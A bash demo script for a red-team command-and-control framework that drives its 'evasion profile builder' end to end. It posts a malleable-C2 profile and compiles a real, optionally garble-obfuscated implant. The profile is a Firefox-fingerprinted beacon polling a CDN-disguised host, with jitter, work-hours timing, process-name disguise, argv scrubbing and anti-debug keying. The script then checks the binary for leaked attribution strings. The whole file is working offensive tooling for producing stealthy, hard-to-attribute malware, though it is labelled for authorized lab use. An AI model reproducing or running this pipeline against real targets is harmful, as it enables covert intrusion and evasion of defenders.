#!/usr/bin/env bash
# ──────────────────────────────────────────────────────────────────────────
#  Evasion Profile Builder — end-to-end pipeline demo (headless)
# ──────────────────────────────────────────────────────────────────────────
#  Exercises the controller's live-build pipeline WITHOUT a browser:
#
#    1. builds + starts a throwaway rascal (so the controller has a local IPC
#       peer to attach to) and a loopback-only controller web UI (`--graph`),
#    2. scrapes the random loopback URL the graph server prints,
#    3. shapes a malleable-C2 profile (Firefox/CDN identity + jitter + keying),
#    4. asks the build API to compile a REAL payload — by default with the
#       `docker` strategy, so the actual `go build` runs inside the isolated
#       `rd-kitgen-builder` container (`--network none`, repo mounted read-only),
#    5. streams the pipeline stages over SSE (kitgen/compile/package …),
#    6. downloads the artifact and verifies it: it is a real ELF, and a
#       strings-scan proves NO framework/attribution strings leaked in (OPSEC).
#
#  Nothing is pushed anywhere; the auto-generated signing key never leaves the
#  loopback stream and is written 0600 into the work dir (never logged / argv).
#
#  Env knobs:
#    STRATEGY=docker|host-kitgen|raw-host|release-download   (default docker)
#    TARGET_OS=linux|windows|darwin     TARGET_ARCH=amd64|arm64   (default linux/amd64)
#    MODE=stageless|staged|nim-loader   (default stageless)
#    GARBLE=1                           (obfuscate; needs garble on PATH for raw-host)
#    KEEP=1                             (keep the built artifact + work dir on exit)
#    INTERACTIVE=1                      (after the run, keep the UI up to experiment;
#                                        Ctrl-C tears down — add KEEP=1 to retain it)
#    DOCKER=/path/to/docker             MESH_PSK=<psk>
#
#  Run mode: with no INTERACTIVE env set and a TTY, the script ASKS whether to run
#  headless or interactive. You can skip the prompt with an argument or the env var:
#      ./evasion-builder-demo.sh headless        ./evasion-builder-demo.sh interactive
#      INTERACTIVE=1 ./evasion-builder-demo.sh   (CI-safe: no prompt)
#  In interactive mode the run's generated signing key is printed for you.
#
#  AUTHORIZED RED-TEAM / LAB USE ONLY.
# ──────────────────────────────────────────────────────────────────────────
set -euo pipefail

# ── Locate the repo root (this script lives in demos/evasion-builder/) ──
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"

# ── Config ──
DOCKER="${DOCKER:-$(command -v docker 2>/dev/null || echo /opt/homebrew/bin/docker)}"
STRATEGY="${STRATEGY:-docker}"
TARGET_OS="${TARGET_OS:-linux}"
TARGET_ARCH="${TARGET_ARCH:-amd64}"
MODE="${MODE:-stageless}"
GARBLE="${GARBLE:-0}"
KEEP="${KEEP:-0}"
# Run mode. INTERACTIVE=1 keeps the rascal + controller graph UI running after the
# automated run so you can open the browser and experiment yourself (build more
# profiles, hit Execute again); Ctrl-C then scrubs everything (leave-no-trace; add
# KEEP=1 to retain the artifact + key). INTERACTIVE=0 is the headless one-shot run.
# If INTERACTIVE is NOT set in the environment AND stdin is a TTY, the script ASKS
# which mode you want (choose_mode below). You can also pass it as an argument:
#     ./evasion-builder-demo.sh headless      ./evasion-builder-demo.sh interactive
if [ -n "${INTERACTIVE+x}" ]; then INTERACTIVE_SET=1; else INTERACTIVE_SET=""; fi
INTERACTIVE="${INTERACTIVE:-0}"
PSK="${MESH_PSK:-evasion-builder-demo-psk}"

# ── Colors ──
C_RESET=$'\033[0m'; C_BOLD=$'\033[1m'; C_GRAY=$'\033[90m'
C_GREEN=$'\033[32m'; C_YELLOW=$'\033[33m'; C_RED=$'\033[31m'; C_CYAN=$'\033[36m'
say()  { echo -e "  ${C_GRAY}$*${C_RESET}"; }
ok()   { echo -e "  ${C_GREEN}✓${C_RESET} $*"; }
warn() { echo -e "  ${C_YELLOW}!${C_RESET} $*"; }
die()  { echo -e "  ${C_RED}✗ $*${C_RESET}" >&2; exit 1; }
hdr()  { echo -e "\n${C_BOLD}${C_CYAN}▸ $*${C_RESET}"; }

WORKDIR="$(mktemp -d "${TMPDIR:-/tmp}/evasion-demo.XXXXXX")"
BIN="$WORKDIR/bin"; mkdir -p "$BIN"
RASCAL_PID=""; CTL_PID=""; STREAM_PID=""

cleanup() {
    [ -n "$STREAM_PID" ] && kill "$STREAM_PID" 2>/dev/null || true
    [ -n "$CTL_PID" ]    && kill "$CTL_PID"    2>/dev/null || true
    [ -n "$RASCAL_PID" ] && kill "$RASCAL_PID" 2>/dev/null || true
    if [ "$KEEP" = "1" ]; then
        warn "KEEP=1 — leaving work dir ${C_CYAN}$WORKDIR${C_RESET} (artifact + key inside)"
    else
        rm -rf "$WORKDIR" 2>/dev/null || true
    fi
}
trap cleanup EXIT INT TERM

banner() {
    echo -e "${C_BOLD}${C_CYAN}"
    echo "  ╔══════════════════════════════════════════════════════════════╗"
    echo "  ║   Evasion Profile Builder — live pipeline demo (headless)      ║"
    echo "  ╚══════════════════════════════════════════════════════════════╝"
    echo -e "${C_RESET}"
    local run="headless"; [ "$INTERACTIVE" = "1" ] && run="interactive"
    say "strategy=${C_CYAN}${STRATEGY}${C_GRAY}  target=${C_CYAN}${TARGET_OS}/${TARGET_ARCH}${C_GRAY}  mode=${C_CYAN}${MODE}${C_GRAY}  garble=${GARBLE}  run=${C_CYAN}${run}${C_GRAY}"
    say "work dir: $WORKDIR"
}

require() { command -v "$1" >/dev/null 2>&1 || die "missing dependency: $1"; }

# ── Decide headless vs interactive: honor an explicit arg/env, else ask on a TTY ──
choose_mode() {
    # An explicit CLI arg always wins.
    case "${1:-}" in
        headless|head|h)     INTERACTIVE=0; return ;;
        interactive|inter|i) INTERACTIVE=1; return ;;
        "" ) ;;  # no arg → fall through
        * )  die "unknown mode '$1' (use: headless | interactive)" ;;
    esac
    # An explicit INTERACTIVE=... in the environment also wins (no prompt — CI-safe).
    [ -n "$INTERACTIVE_SET" ] && return
    # No override and no TTY (piped / CI) → keep the default (headless).
    [ -t 0 ] || return
    hdr "How do you want to run?"
    echo -e "  ${C_CYAN}1${C_RESET}) headless    — run the automated pipeline, verify the artifact, then exit + scrub ${C_GRAY}(default)${C_RESET}"
    echo -e "  ${C_CYAN}2${C_RESET}) interactive — same run, then KEEP the graph UI up so you can experiment yourself"
    printf "  ${C_GRAY}choice [1]:${C_RESET} "
    local ans=""; read -r ans || ans=""
    case "$ans" in
        2|i|interactive) INTERACTIVE=1; say "→ interactive: the UI stays up after the run (Ctrl-C scrubs)" ;;
        *)               INTERACTIVE=0; say "→ headless: one-shot automated run" ;;
    esac
}

# ── Preflight ──
preflight() {
    hdr "Preflight"
    require curl; require jq; require go
    ok "curl / jq / go present"
    if [ "$STRATEGY" = "docker" ]; then
        [ -x "$DOCKER" ] || command -v "$DOCKER" >/dev/null 2>&1 || die "docker not found (set DOCKER=...) — or run with STRATEGY=host-kitgen"
        "$DOCKER" info >/dev/null 2>&1 || die "docker daemon not reachable — start Docker or use STRATEGY=host-kitgen"
        ok "docker reachable: $("$DOCKER" version --format '{{.Server.Version}}' 2>/dev/null || echo '?')"
        say "the payload compile will run inside the ${C_CYAN}rd-kitgen-builder${C_GRAY} container (--network none)"
    fi
    [ -f "$ROOT/go.mod" ] || die "repo root not found at $ROOT"
}

# ── Build the two binaries we drive the demo with ──
build_bins() {
    hdr "Building controller + rascal (host)"
    ( cd "$ROOT" && go build -o "$BIN/controller" ./controller/ ) || die "controller build failed"
    ( cd "$ROOT" && go build -o "$BIN/rascal" ./rascal/ )         || die "rascal build failed"
    ok "controller + rascal built"
}

# ── Start a throwaway rascal so the controller has a local IPC peer ──
start_rascal() {
    hdr "Starting a throwaway rascal (local IPC peer)"
    MESH_PSK="$PSK" "$BIN/rascal" --psk "$PSK" --discovery mdns \
        > "$WORKDIR/rascal.log" 2>&1 &
    RASCAL_PID=$!
    for _ in $(seq 1 20); do
        kill -0 "$RASCAL_PID" 2>/dev/null || die "rascal exited early — see $WORKDIR/rascal.log"
        grep -q "Node started" "$WORKDIR/rascal.log" 2>/dev/null && break
        sleep 0.5
    done
    ok "rascal up (pid $RASCAL_PID)"
}

# ── Start the loopback-only controller web UI and scrape its URL ──
start_controller() {
    hdr "Starting controller graph UI (loopback-only)"
    # Feed one line then hold the REPL open on a blocking read so the controller
    # (and its web server) stays alive; MESH_PSK matches the rascal's IPC socket.
    # A long hold in interactive mode; the automated run only needs the ~15 min.
    local ctl_hold=900; [ "$INTERACTIVE" = "1" ] && ctl_hold=86400
    ( echo ""; sleep "$ctl_hold" ) | MESH_PSK="$PSK" "$BIN/controller" --graph \
        > "$WORKDIR/controller.log" 2>&1 &
    CTL_PID=$!
    BASE=""
    for _ in $(seq 1 40); do
        kill -0 "$CTL_PID" 2>/dev/null || { sed 's/\x1b\[[0-9;]*m//g' "$WORKDIR/controller.log" | tail -5; die "controller exited — see $WORKDIR/controller.log"; }
        BASE="$(grep -oE 'http://127\.0\.0\.1:[0-9]+' "$WORKDIR/controller.log" | head -1 || true)"
        [ -n "$BASE" ] && break
        sleep 0.5
    done
    [ -n "$BASE" ] || die "graph URL not seen — see $WORKDIR/controller.log"
    ok "graph UI on ${C_CYAN}${BASE}${C_RESET}  ${C_GRAY}(loopback-only, no auth by design)${C_RESET}"
}

# ── Show a few built-in presets + preview our profile's rest-gaps ──
show_profiles() {
    hdr "Built-in evasion presets"
    curl -s "$BASE/api/evasion/profiles" | jq -r '.names | "  " + (. | join(", "))' || warn "profiles listing failed"

    hdr "Profile preview / honesty (rest-gaps for ${TARGET_OS})"
    curl -s "$BASE/api/evasion/analyze" -H 'Content-Type: application/json' \
      -d "{\"goos\":\"$TARGET_OS\",\"profile\":$(profile_json)}" \
      | jq -r '(.restgaps // []) as $r | if ($r|length)>0 then ($r[] | "  ⚠ " + .) else "  (no rest-gaps for this profile on this OS)" end' \
      || warn "analyze failed"
}

# ── The malleable-C2 profile we build the payload against ──
profile_json() {
cat <<'JSON'
{
  "name": "evasion-demo",
  "desc": "Firefox-fingerprinted beacon behind a CDN edge (demo)",
  "network": {
    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0",
    "tls_hello": "firefox",
    "headers": { "Accept-Language": "en-US,en;q=0.5", "DNT": "1" },
    "poll_url": "https://cdn.example.com/assets/v3/sync",
    "endpoints": ["/assets/v3/sync", "/assets/v3/telemetry", "/static/img/px.gif"],
    "tls_mimic_sni": "cdn.example.com",
    "poll_min_ms": 15000,
    "poll_max_ms": 90000,
    "jitter_sigma": 0.6,
    "jitter_burst": true,
    "work_hours_start": 8, "work_hours_end": 20,
    "sleep_start": 22, "sleep_end": 6
  },
  "disguise": { "process_name": "cdn-sync", "scrub_argv": true },
  "keying": { "min_cpus": 2, "abort_if_debugged": true }
}
JSON
}

# ── Kick off the build and return the job id ──
start_build() {
    hdr "Starting build  (${C_CYAN}${STRATEGY}${C_RESET} strategy)"
    local garble="false"; [ "$GARBLE" = "1" ] && garble="true"
    local body
    body="$(jq -n \
        --arg goos "$TARGET_OS" --arg goarch "$TARGET_ARCH" \
        --arg mode "$MODE" --arg strategy "$STRATEGY" \
        --argjson garble "$garble" --argjson profile "$(profile_json)" \
        '{goos:$goos, goarch:$goarch, mode:$mode, strategy:$strategy, garble:$garble, profile:$profile}')"
    local resp; resp="$(curl -s "$BASE/api/evasion/build" -H 'Content-Type: application/json' -d "$body")"
    JOB="$(echo "$resp" | jq -r '.job // empty')"
    [ -n "$JOB" ] || die "build not started: $(echo "$resp" | jq -r '.error // .')"
    ok "job ${C_CYAN}${JOB}${C_RESET} accepted"
    if [ "$STRATEGY" = "docker" ]; then
        say "first docker run also builds the ${C_CYAN}rd-kitgen-builder${C_GRAY} image — this can take a minute"
    fi
}

# ── Follow the SSE pipeline until done/error ──
follow_stream() {
    hdr "Pipeline"
    : > "$WORKDIR/done.json"; : > "$WORKDIR/error.json"
    # Read the SSE line-by-line; write terminal events to files (the pipe runs in
    # a subshell so vars would not survive). The private key is saved 0600 and
    # NEVER echoed to stdout / the log.
    ( curl -sN --max-time 1200 "$BASE/api/evasion/build/stream?job=$JOB" || true ) \
    | while IFS= read -r line; do
        case "$line" in data:*) ;; *) continue ;; esac
        local json="${line#data: }"
        local typ; typ="$(echo "$json" | jq -r '.type // empty' 2>/dev/null || true)"
        case "$typ" in
            stage)
                local st sta det
                st="$(echo "$json"  | jq -r '.stage  // ""')"
                sta="$(echo "$json" | jq -r '.state  // ""')"
                det="$(echo "$json" | jq -r '.detail // ""')"
                case "$sta" in
                    done)    echo -e "  ${C_GREEN}✓${C_RESET} ${st} ${C_GRAY}${det}${C_RESET}" ;;
                    failed)  echo -e "  ${C_RED}✗${C_RESET} ${st} ${C_GRAY}${det}${C_RESET}" ;;
                    skipped) echo -e "  ${C_GRAY}○ ${st} (skipped) ${det}${C_RESET}" ;;
                    *)       echo -e "  ${C_YELLOW}…${C_RESET} ${st} ${C_GRAY}${det}${C_RESET}" ;;
                esac ;;
            log)
                echo -e "     ${C_GRAY}$(echo "$json" | jq -r '.line // ""')${C_RESET}" ;;
            keypair)
                local priv pub
                priv="$(echo "$json" | jq -r '.privKey // ""')"
                pub="$(echo  "$json" | jq -r '.pubKey  // ""')"
                printf '%s' "$priv" > "$WORKDIR/operator.key"
                printf '%s' "$pub"  > "$WORKDIR/operator.pub"
                chmod 600 "$WORKDIR/operator.key" 2>/dev/null || true
                echo -e "  ${C_YELLOW}🔑${C_RESET} auto-generated signing keypair (loopback only)"
                echo -e "     pub:  ${C_GRAY}${pub}${C_RESET}"
                if [ "$INTERACTIVE" = "1" ]; then
                    # Operator explicitly chose interactive on a loopback demo → show it now.
                    echo -e "     priv: ${C_BOLD}${priv}${C_RESET}"
                    echo -e "     ${C_GRAY}(also saved 0600 → $WORKDIR/operator.key; this signs the payload — the${C_RESET}"
                    echo -e "     ${C_GRAY} loopback UI itself needs no login. Use ${C_RESET}sign <priv>${C_GRAY} if a controller wants auth)${C_RESET}"
                else
                    echo -e "     priv: ${C_GRAY}saved 0600 → $WORKDIR/operator.key (never logged; re-run interactive to show it)${C_RESET}"
                fi ;;
            done)  echo "$json" > "$WORKDIR/done.json"; break ;;
            error) echo "$json" > "$WORKDIR/error.json"; break ;;
        esac
    done
    if [ -s "$WORKDIR/error.json" ]; then
        die "build failed: $(jq -r '.detail // .' "$WORKDIR/error.json")"
    fi
    [ -s "$WORKDIR/done.json" ] || die "stream ended without a 'done' event — see $WORKDIR/controller.log"
}

# ── Download + verify the artifact ──
verify_artifact() {
    hdr "Artifact"
    local name size sha
    name="$(jq -r '.artifact // "payload"' "$WORKDIR/done.json")"
    size="$(jq -r '.size // 0'  "$WORKDIR/done.json")"
    sha="$(jq -r '.sha256 // ""' "$WORKDIR/done.json")"
    local out="$WORKDIR/$name"
    curl -s "$BASE/api/evasion/build/artifact?job=$JOB" -o "$out" || die "artifact download failed"
    [ -s "$out" ] || die "artifact is empty"
    ok "downloaded ${C_CYAN}${name}${C_RESET}  ($(wc -c < "$out" | tr -d ' ') bytes, engine sha256=${sha:0:16}…)"
    say "type: $(file -b "$out" 2>/dev/null || echo unknown)"

    # OPSEC tripwire. Two tiers, matching the framework's own contract (CLAUDE.md):
    #   1. Attribution/name strings (raccoon*/BenjiTrapp) MUST NEVER appear — the
    #      module path is deliberately generic (internal/sync-mesh) so they don't.
    #      This is the enforced CI gate; any hit is a hard failure.
    #   2. internal/sync-mesh import paths are baked in by the Go linker regardless
    #      of -trimpath; only a garbled build strips them. This demo posts
    #      {"garble": true} without "garbleLiterals", so GARBLE=1 means
    #      `garble -tiny -seed=random` here — not -literals. So they are EXPECTED
    #      in a GARBLE=0 build and only a failure when GARBLE=1 was requested.
    hdr "OPSEC string check"
    if ! command -v strings >/dev/null 2>&1; then
        warn "'strings' not available — skipped OPSEC scan"; return
    fi
    local names paths
    names="$(strings "$out" | grep -iE 'raccoons-den|raccoon|benjitrapp' || true)"
    paths="$(strings "$out" | grep -c 'internal/sync-mesh' || true)"
    if [ -n "$names" ]; then
        warn "attribution/name strings leaked into the artifact:"
        printf '     %s\n' $(printf '%s\n' "$names" | head -8)
        die "OPSEC check FAILED (this is the enforced CI tripwire)"
    fi
    ok "no framework/attribution strings in the binary (the enforced CI tripwire is clean)"
    if [ "$GARBLE" = "1" ]; then
        if [ "$paths" -gt 0 ]; then
            warn "$paths 'internal/sync-mesh' import paths survived a GARBLE=1 build — expected 0"
            die "OPSEC check FAILED (garble did not strip package paths)"
        fi
        ok "garble stripped all internal package paths (production-grade)"
    else
        say "note: ${paths} 'internal/sync-mesh' import paths are present — expected for a"
        say "      non-garbled build; the ${C_CYAN}GARBLE=1${C_GRAY} (garble -tiny -seed=random) build strips them."
        say "      re-run with ${C_CYAN}GARBLE=1${C_GRAY} to verify a hardened payload."
    fi
}

summary() {
    hdr "Done"
    ok "the evasion pipeline produced a verified, OPSEC-clean payload"
    say "profile → build (${STRATEGY}) → stream → artifact → verify all green"
    if [ "$KEEP" = "1" ]; then
        say "artifact + key kept under $WORKDIR"
    elif [ "$INTERACTIVE" != "1" ]; then
        say "work dir scrubbed (leave-no-trace); re-run with KEEP=1 to inspect the artifact"
        say "re-run with ${C_CYAN}INTERACTIVE=1${C_GRAY} to keep the UI up and experiment yourself"
    fi
}

# ── INTERACTIVE=1: hand the still-running UI to the operator and block ──
interactive_hold() {
    hdr "Interactive — experiment yourself"
    ok "the throwaway rascal + controller graph UI are still running"
    echo -e "  ${C_CYAN}Graph UI${C_RESET}   ${C_BOLD}${BASE}${C_RESET}"
    say "open the ${C_CYAN}Evasion${C_GRAY} builder → tweak the profile → hit ${C_CYAN}Execute${C_GRAY} to build again live"
    say "the local throwaway rascal shows up as a peer you can task (loopback-only, no auth by design)"
    # ── Login / signing key. The graph UI here is loopback-only (no auth), so no
    #    login is required — but since the operator explicitly chose interactive,
    #    surface the run's generated signing key so it's in hand (it signs the built
    #    payload; use `sign <priv>` if you attach a controller that requires it).
    if [ -s "$WORKDIR/operator.key" ]; then
        echo ""
        echo -e "  ${C_BOLD}${C_CYAN}🔑 signing key for this run${C_RESET} ${C_GRAY}(the UI itself needs no login — loopback)${C_RESET}"
        [ -s "$WORKDIR/operator.pub" ] && echo -e "     ${C_GRAY}public :${C_RESET} $(cat "$WORKDIR/operator.pub")"
        echo -e "     ${C_GRAY}private:${C_RESET} $(cat "$WORKDIR/operator.key")"
        echo -e "     ${C_GRAY}(paste into ${C_RESET}sign <priv>${C_GRAY} in a controller REPL / the UI sign-in if one demands auth)${C_RESET}"
    fi
    echo ""
    say "artifact + generated key are under $WORKDIR"
    echo ""
    if [ "$KEEP" = "1" ]; then
        say "press ${C_CYAN}Ctrl-C${C_GRAY} to stop the procs; KEEP=1 → the work dir is retained for inspection"
    else
        say "press ${C_CYAN}Ctrl-C${C_GRAY} to tear everything down (leave-no-trace: work dir + procs scrubbed)"
    fi
    # Block until the controller exits or the operator interrupts (the EXIT/INT trap
    # then runs cleanup). If the controller dies on its own, stop waiting.
    while kill -0 "$CTL_PID" 2>/dev/null; do sleep 2; done
    warn "controller exited — see $WORKDIR/controller.log"
}

main() {
    choose_mode "${1:-}"
    banner
    preflight
    build_bins
    start_rascal
    start_controller
    show_profiles
    start_build
    follow_stream
    verify_artifact
    summary
    [ "$INTERACTIVE" = "1" ] && interactive_hold
}
main "$@"
